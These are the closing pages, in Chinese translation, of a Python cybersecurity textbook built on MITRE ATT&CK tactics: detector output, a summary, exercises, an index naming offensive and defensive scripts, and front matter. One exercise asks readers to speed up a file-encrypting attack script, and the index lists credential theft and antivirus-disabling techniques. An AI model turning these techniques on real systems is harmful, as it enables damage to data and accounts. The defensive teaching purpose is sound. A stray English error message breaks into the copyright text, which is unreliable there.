如图所示，在 Windows 上运行代码会显示密码更改的日期和时间以及执行更改的账户。这些信息可能有助于将更改追溯到可能发起它的恶意软件。

在 Linux 上使用 `sudo` 运行代码会产生以下输出：

```
> sudo python DetectPasswordChange.py
Password of testuser changed on 09/30/2021
```

如图所示，Linux 没有提供像 Windows 那样详细的密码更改信息。它只显示密码更改的日期，而不显示时间或执行更改的账户。

## 总结

本章探讨了如何将 Python 代码应用于 MITRE ATT&CK 框架的“影响”战术。该战术侧重于对目标系统造成破坏或损害。第一组代码示例探讨了使用数据加密造成破坏。攻击代码加密目标系统上的文件，而防御代码使用熵来识别可能已加密的文件。本章的其余部分讨论了使用密码更改来拒绝用户账户访问。示例 Python 代码更改用户密码并检测 Windows 和 Linux 系统上的密码更改。

## 建议练习

1.  修改 `DataEncryption` 以使用线程并行加密多个文件。
2.  使用 `psutil` 模块识别具有打开句柄的、扩展名为 `.docx` 的文件的进程。
3.  修改 Windows 的 `DetectPasswordChange` 代码，使其仅在 `Subject` 账户是远程登录时才报告。

## 索引

A

access argument, 61

accessAdminShare function, 144

Account Access Removal technique, 205–211

Account Discovery technique, 126–133

AccountAccessRemoval.py file, 206

ACK number, 8

Active Directory Service Interfaces (ADSI) Component Object Model (COM), 207

Active Scanning technique, 2–9

add_answer function, 16

AddClipboardFormatListener function, 161

ADMINS$, 144

admin shares

- enabling full access to, 143–144
- executing commands on, 144
- exploiting, 142–145
- managing for defenders, 145–148
- transferring files via, 144

Administrator accounts, 127–128, 131–132

Advanced Settings dialog, 72

AES encryption algorithm, 109, 172

alternate data streams (ADS)

- about, 96–97
- detecting, 98–102
- detecting with PowerShell, 100–101
- hiding files in, 96–98
- in Python, 97–98

AlternateDataStreams.py file, 97

Alternative Protocols technique, 184–191

antivirus, disabling, 90–93

archive files, searching, 165

-argumentlist <name>, 41

audit events, enabling, 71–73

audit logs, monitoring, 73–75

authentication attempts, detecting, 147–148

Autorun

- detecting processes, 36
- detecting scripts, 34–36
- exploiting, 31–34
- finding scripts, 36
- generating files, 33–34

Autorun keys

- about, 57–60
- disabling antivirus, 90–93
- identifying, 81
- modifying with Python, 60–61

AutorunDetection.py file, 35

Autorun.inf file, 33–34

AutorunSetup.py file, 31–32

B

Base64 encoding, 117–118, 181, 190

Berkeley Packet Filter (BPF) syntax, 7

Boot or Logon Autostart Execution technique, 56–65

Boot or Logon Initialization Scripts technique, 78–81

C

calcEntropy function, 175

calculating file entropies, 204–205

catching signals, 95

changeCriteria function, 207

ChangePath.py file, 65–66

CheckAutorun function, 36, 63

CheckFileEntropies.py file, 203–204

checkLinuxPasswordChange function, 210–211

CheckValidTask function, 52

checkWindowsPasswordChange function, 210

Chrome (Google)

- accessing master key, 108
- monitoring passwords, 110–114
- querying login data database, 108–109

ChromeDump.py file, 106–107

--clean argument, 33

clients

- alternative protocol, 185–186
- encrypted channel, 171–172
- non-application layer, 193
- protocol tunneling, 177

Clipboard Data technique, 158–162

`CloseClipboard` **function**, 159

code, executing with WMI, 40–42

Collection tactic

- about, 157–158, 166
- Clipboard Data technique, 158–162
- Email Collection technique, 162–166
- suggested exercises, 166–167

Command and Control tactic

- about, 169–170, 182
- Encrypted Channel technique, 170–176
- Protocol Tunneling technique, 176–181
- suggested exercises, 182

commands, executing on admin shares, 144

`compareData` **function**, 211

converting Python scripts to Windows executables, 32–33

CozyCar, 177

`CreateDecoyContent.py` **file**, 137–138

`createFakeCookie` **function**, 152

`CreateFakeCookie.py` **file**, 151–152

## 凭据访问战术

- 概述，105–106，123
- 从密码存储获取凭据技术，106–114
- 网络嗅探技术，114–123
- 建议练习，123

从密码存储获取凭据技术，106–114

`cursor.fetchall` 函数，109

## D

数据

- 剪贴板，159
- 电子邮件，162–164
- 为影响而加密，200–202

数据发现，135，158–160

为影响而加密数据技术，200–205

数据渗出。*参见* 渗出战术

数据流。*参见* 交替数据流 (ADS)。

`DataEncryption.py` 文件，200–201

`datetime.now()` 函数，49

欺骗性响应，构建，8–9

诱饵防病毒进程，创建，94–95

`DecoyCredentials.py` 文件，120–121

`DecoyProcess.py` 文件，94

`decrypt` 函数，173

解密，109，202

默认账户，查找，20–24

防御者

- 账户监控，24–41
- DNS 探测，13–17
- 管理管理共享，145–148
- 管理剪贴板，160–162
- 网络扫描，6–9
- 注册表监控，62–65
- 计划任务，50–53
- Windows 路径管理，69–76
- WMI 事件监控，42–47

## 防御规避战术

- 概述，89–90，102
- 隐藏痕迹技术，95–102
- 损害防御技术，90–95
- 建议练习，103

目标 IP 地址，4，5

目标端口，4

DetectAdminLogin.py 文件，131–132

DetectADS.py 文件，99

DetectAlternativeProtocol.py 文件，189–190

DetectAntivirusService.py 文件，91–92

DetectBruteForce.py 文件，28–29

DetectDecoyCookie.py 文件，152

DetectEncryptedTraffic.py 文件，174–175

DetectLocalStateAccess.py 文件，112–113

DetectLogonScript.py 文件，80–81

DetectNonApplicationProtocol.py 文件，195–196

DetectPasswordChange.py 文件，208–209

detectPathModification 函数，75

DetectPathModificationEvent.py 文件，74–75

DetectPathModificationRegistry.py 文件，69–70

DetectRegistryAutorun.py 文件，62–63

DetectSMB.py 文件，145–146

目录，使用 Python 遍历，99–100

dirnames，99

dirpath，99

禁用防病毒软件，92–93

## 发现战术

- 概述，125–126，138–139
- 账户发现技术，126–133
- 文件和目录发现技术，133–138
- 建议练习，139

DNS 查询，12–13

DNS 请求，15

DNS 响应，15–16

DNS 扫描，3，5

DNSExfiltrationClient.py 文件，185

DNSExfiltrationServer.py 文件，186–187

DNSExploration.py 文件，10–11

DNSRequest 函数，12

DNSScan 函数，5–6

do_GET 函数，178

域名系统 (DNS)，10–17

下载代码选项卡，2

重复项，检测，85

## E

`editPathValue` 函数，67

电子邮件收集技术，162–166

嵌入数据，检测，190–191

`EmptyClipboard` 函数，159

启用

- 审计事件，71–73
- 文件审计，110–111
- 完全访问管理共享，143–144

编码数据，识别，181

编码算法，190

`encrypt` 函数，172

加密通道客户端，171–172

加密通道服务器，172–173

加密通道技术，170–176

`EncryptedChannelClient.py` 文件，171

`EncryptedChannelServer.py` 文件，172–173

加密

- 为影响而加密数据，200–202
- 检测加密流量，175–176
- 文件，202

熵，175，190，204–205

事件代码，26

事件监控，防御者使用 WMI，42–47

EvtNext 函数，45

EvtQuery 函数，45

EvtRender 函数，45

executeRemoteScript 函数，144

## 执行战术

- 概述，39–40，53
- 计划任务/作业，47–53
- 建议练习，53
- Windows 管理规范 (WMI)，40–47

## 渗出战术

- 概述，183–184，197
- 替代协议技术，184–191
- 非应用层协议技术，191–197
- 建议练习，197

expect 函数，23

ExtractSMTP 函数，118

ExtractTelnet 函数，120

## F

字段数据，提取，181

文件和目录发现技术，133–138

文件传输协议 (FTP)，嗅探密码，116–117

FileDiscovery.py 文件，133–134

文件名，99

文件

- 归档文件，搜索，165
- 计算熵，204–205
- 解密，202
- 检测加密，203–205
- 启用审计，110–111
- 加密，202
- 查找，204
- 隐藏在交替数据流中，96–98
- 蜜罐文件，136–138
- 识别要加密的文件，201–202
- 识别有价值的文件，133–134
- 监控操作，146–147
- 解析不同格式，135–136
- 通过管理共享传输，144

`FindEmailArchives.py` 文件，164–165

`findFiles` 函数，204

`findModules` 函数，85

`findPII` 函数，135

标志，28

`Flags`，45

文件夹，133–134，136–138。*另见* 文件

`ftplib` 库，121

## G

`GetClipboardData` 函数，159

`GetClipboardOwner` 函数，161–162

GetDriveType 函数，36

gethostbyaddr 函数，12–13

Get-Item 实用程序，100–101

GetLogicalDriveStrings 函数，35–36

getpwall 函数，207

getTimestamps 函数，138

GetWindowThreadProcessID 函数，162

glob 库，165

Google Chrome。*参见* Chrome (Google)。

## H

隐藏痕迹技术，95–102

在交替数据流中隐藏文件，96–98

分层文件系统 (HFS)，96

### 劫持执行流技术

- 概述，65，81
- 检测可疑 Python 库，83–86
- 注入恶意 Python 库，82–83
- 修改 Windows 路径，65–69
- 防御者的路径管理，69–76

HKU 蜂巢，搜索，64

蜜罐文件和文件夹，创建，136–138

HoneyResolver.py 文件，14–15

HoneyScan.py 文件，6–7

主机，150

HostSearch 函数，12

HTTP(S) 协议，177

hwnd，161

## I

`--icon=icon`，33

## 影响战术

- 概述，199–200，211
- 账户访问移除技术，205–211
- 为影响而加密数据技术，200–205
- 建议练习，212

损害防御技术，90–95

在 `scapy` 中实现 SYN 扫描，4–5

导入，识别，85

## 初始访问战术

- 概述，19–20，37
- 通过可移动介质复制技术，31–36
- 建议练习，37
- 有效账户技术，20–31

初始化向量 (IV)，109

注入恶意 Python 库，82–83

`invoke-wmimethod win32_process`，41

IP 地址，8

## K

密钥，60，61，68

## L

`LastLogin.py` 文件，130

## 横向移动战术

- 概述，141–142，154
- 远程服务技术，142–148
- 建议练习，155
- 使用替代认证材料技术，148–154

库。*参见* 特定库

Linux 密码，207，210–211

`LocalEmailFiles.py` 文件，163

`--log-level=ERROR`，33

登录脚本，79–81

`LogonScript.py` 文件，78–79

logtype，28

`lparam`，161

## M

MAC 地址，8

`main` 函数，12

恶意登录脚本，创建，78–80

恶意 Python 库，注入，82–83

恶意任务，计划，47–50

`malicious.py` 文件，33

Microsoft Office 文件，135

## MITRE ATT&CK 框架

- 概述，1–2
- 收集战术，157–167
- 命令与控制战术，169–182
- 凭据访问战术，105–123
- 防御规避战术，89–102
- 发现战术，125–139
- 执行战术，39–53
- 渗出战术，183–197
- 影响战术，199–212
- 初始访问战术，19–37
- 横向移动战术，141–155
- 持久化战术，55–76
- 权限提升战术，77–87

## MITRE Pre-ATT&CK 框架

- 概述，1，17
- 建议练习，17–18
- 侦察技术，2

操作模式，109

ModifyClipboard.py 文件，158–159

MonitorClipboard.py 文件，160

MonitorDecoyContent.py 文件，136–137

msg，161

## N

name，150

-name create，41

--name=exename，33

namelist 函数，165

net use 命令，144

网络连接，创建欺骗性连接，120–123

网络嗅探技术，114–123

NetworkCredentialSniffing.py 文件，114–115

网络扫描，2–9

新技术文件系统 (NTFS)，96

非应用层协议技术，191–197

NonApplicationClient.py 文件，193

NonApplicationServer.py 文件，193

NTLM 安全服务提供程序 (NTLMSSP) 结构，148

## O

攻击性 DNS 探测，10–13

离线 Outlook 数据文件 (OST)，162

--onefile，33

open() 函数，22

OpenClipboard 函数，159

OpenEventLog() 函数，28

OpenKey 函数，60–61，67，79

os.path.isfile 函数，36

os.system() 函数，34，98

os.walk 函数，99–100

Outlook 数据文件 (PST)，162

输出，解析，109

## P

pandas 库，175

解析

- 不同文件格式，135–136
- 输出，109
- PowerShell 输出，101–102

密码

- 访问 Windows 策略，128–129
- 解密，109
- FTP，116–117
- Linux，207，210–211
- 监控 Chrome，110–114
- SMTP，117–119
- 使用 scapy 嗅探，114–121
- Windows，207，209–210

-path，100

Path，45

持久化策略

- 概述，55–56，76
- 引导或登录自动启动执行技术，56–62
- 劫持执行流技术，65–69
- 建议练习，76

个人身份信息 (PII)，135

基于端口的协议识别，116

端口，8

PortScan.py 文件，3

powershell，41

PowerShell

- 使用 PowerShell 检测 ADS，100–101
- 使用 PowerShell 启动进程，41–42
- 解析输出，101–102

`print` 命令，194

权限提升策略

- 概述，77–78，86
- 引导或登录初始化脚本技术，78–81
- 劫持执行流技术，81–86
- 建议练习，87

进程

- 使用 WMI 创建，41
- 使用 PowerShell 启动，41–42
- 终止，93

`process_iter()` 函数，36

`processPayloads` 函数，175–176

属性对话框，111

协议隧道客户端，177

协议隧道服务器，177–179

协议隧道技术，176–181

`ProtocolDecoder.py` 文件，179–180

`ProtocolTunnelingClient.py` 文件，177

`ProtocolTunnelingServer.py` 文件，178

`psutil` 包，36

`pwd` 命令，144–145

`pyinstaller` 包，32–33

## Python

- 在 Python 中访问 Windows 事件日志，28
- 在 Python 中访问 WMI 事件日志，45
- Python 中的 ADS，97–98
- 将脚本转换为 Windows 可执行文件，32–33
- 创建库，83
- 检测可疑库，83–86
- 如何查找库，82–83
- 使用 Python 修改 Autorun 键，60–61
- 在 Python 中执行 Telnet 查询，23
- 在 Python 中启动 SSH 连接，22
- 使用 Python 遍历目录，99–100

`PythonLibraryMismatch.py` 文件，84

## Q

- 查询，45
- `QueryEventLog` 函数，28，75，209
- `QueryInfoKey` 函数，63，64，70，81，92
- 查询，5，51，63，108–109

## R

- 勒索软件，200
- `rclass`，16
- `rdata`，16
- `ReadEventLog()` 函数，28
- `read_unit()` 函数，23
- `read_until` 函数，121

侦察和资源开发策略

- 概述，1–2
- 主动扫描技术，2–9
- 搜索开放技术数据库技术，9–17
- 技术，2

记录，DNS，11–12

递归，5

RegAutorun.py 文件，57

正则表达式，用于数据发现，135

远程过程调用 (RPC)，40

远程服务技术，142–148

RemoteServices.py 文件，142–143

可移动驱动器，识别，35–36

移除对用户账户的访问权限，205–208

替换剪贴板数据，159

通过可移动介质复制技术，31–36

回复函数，16

requests 库，177

保留，61，68

解析函数，12，15

反向 DNS 查找，12–13

ReverseDNS 函数，12–13

rname，16

root.findall() 方法，46

rtype，16

## S

扫描网络，2–9

scapy，2–6，114–121

计划任务/作业技术，47–53

ScheduleTracker.py 文件，50–51

调度任务，47–53

scipy 库，175

搜索开放技术数据库技术，9–17

searchArchiveFile 函数，165

密钥，109

安全外壳 (SSH)，22

select ProcessId，41

服务器消息块 (SMB)，40，145

服务器

- 概述，28
- 替代协议，186–188
- 加密通道，172–173
- 非应用层，193–194
- 协议隧道，177–179

会话，45

SetClipboardText 函数，159

SetValueEx 函数，61，68，79

signal 库，93，95

信号，捕获，95

SMTP，提取密码，117–119

sniff 函数，7–8

嗅探

- FTP 密码，116–117
- 使用 scapy 嗅探密码，114–121

源端口，4

split() 函数，22，51

sqlite3 库，109

SSHLogin 函数，22

-stream，100

StringInserts 值，30

strip() 函数，22

stripSuffix 函数，15

sub_key，60

SYN 扫描，3–5

SYNScan 函数，4，5–6，7

sys.modules.keys() 函数，85

## T

TaskScheduler.py 文件，47–48

TCP 标志，4，8–9

Telnet，23，119–120

TelnetLogin 函数，23

TerminateAntivirus.py 文件，93

终止进程，93

TestDefaultCredentials.py 文件，20–21

文本文件，135

timedelta 函数，49

时间戳，通过时间戳检测 Path 修改，69–71

流量，使用 scapy 监控，7–8

通过管理共享传输文件，144

ttl，16

type，61，68

## U

UDP 端口号，5

未授权访问，识别默认账户，30

URL 编码，190

使用替代认证材料技术，148–154

用户访问控制 (UAC)，143

用户账户。另请参阅管理员账户

- 概述，130–133
- 收集数据，126–130
- 防御者监控，24–41
- 移除访问权限，205–208

UserDiscovery.py 文件，126–127

## V

有效账户技术，20–31

ValidAccountDetection.py 文件，24–25

value，61，68，150

value_name，61，68

## W

使用 Python 遍历目录，99–100

Web 浏览器，转储凭据，106–110

Web 会话 Cookie，149–154

WebSessionCookieHijack.py 文件，149

`win32api` 包，35–36

`win32evtlog` 库，28，45，85，132

`win32evtlog.py`，83

`win32file` 包，35–36

`Win32_group` 函数，128

## Windows

- 访问密码策略，128–129
- 更改密码，207
- 将可执行 Python 脚本转换为 Windows 可执行文件，32–33
- 检测密码更改，209–210
- 利用注册表 Autorun，56–62
- 登录类型，27
- 防御者监控注册表，62–65
- 查询注册表键，63

Windows 数据保护 API (DPAPI)，108

Windows 事件日志，25–28，43–44

## Windows 管理规范 (WMI)

- 概述，40，98，207
- 在 Python 中访问事件日志，45
- 防御者事件监控，42–47
- 使用 WMI 执行代码，40–42

Windows `Path`，65–71

`winreg` 库，60，67

擦除器，200

`WMIDetection.py` 文件，42–43

`WMIExecution.py` 文件，40–41

`wparam`，161

Write-Host，42

## X

XML 数据，在事件日志中处理，45–46

xml.etree.ElementTree.fromstring 函数，45–46

版权所有 © 2022 John Wiley & Sons, Inc. 保留所有权利。
由 John Wiley & Sons, Inc. 出版，新泽西州霍博肯。
同时在加拿大出版。

978-1-119-85064-9
978-1-119-85070-0 (ebk.)
978-1-119-85065-6 (ebk.)

未经出版商事先书面许可，或未向版权结算中心公司（地址：222 Rosewood Drive, Danvers, MA 01923, (978) 750-8400, 传真 (978) 750-44The request was rejected because it was considered high risk

**商标声明：** WILEY 和 Wiley 标志是 John Wiley & Sons, Inc. 及其关联公司在美国和其他国家/地区的商标或注册商标，未经书面许可不得使用。Python 是 Python Software Foundation 的注册商标。所有其他商标均为其各自所有者的财产。John Wiley & Sons, Inc. 与本书中提及的任何产品或供应商均无关联。

封面图片：© Alexander/Adobe Stock

封面设计：Wiley/Michael E. Trent

# 致瑞秋

# 关于作者

**霍华德·E·波斯顿三世** 是一位专注于区块链和网络安全的自由顾问和内容创作者。他开发并教授了十多门课程，探索和解释网络安全的各个方面，并在不同平台上撰写了数百篇相关文章。霍华德·波斯顿还是多篇安全主题学术论文的作者，并在国际安全会议上就区块链和网络安全发表过演讲。

# 致谢

感谢我的技术编辑本·赫鲁斯卡以及 Wiley 出色的团队，没有他们，这本书不可能完成。

# 关于技术编辑

**本杰明·赫鲁斯卡** 是美国空军的军官和计算机工程师，他于 2008 年加入空军。他在广泛的计算学科领域拥有丰富的军事工程经验，包括嵌入式射频系统开发、IT 和网络安全工具开发、软件开发、漏洞分析、网络安全事件响应、大数据工程与分析、ICAM 开发以及技术领导。

# WILEY 最终用户许可协议

请访问 [www.wiley.com/go/eula](http://www.wiley.com/go/eula) 获取 Wiley 电子书最终用户许可协议。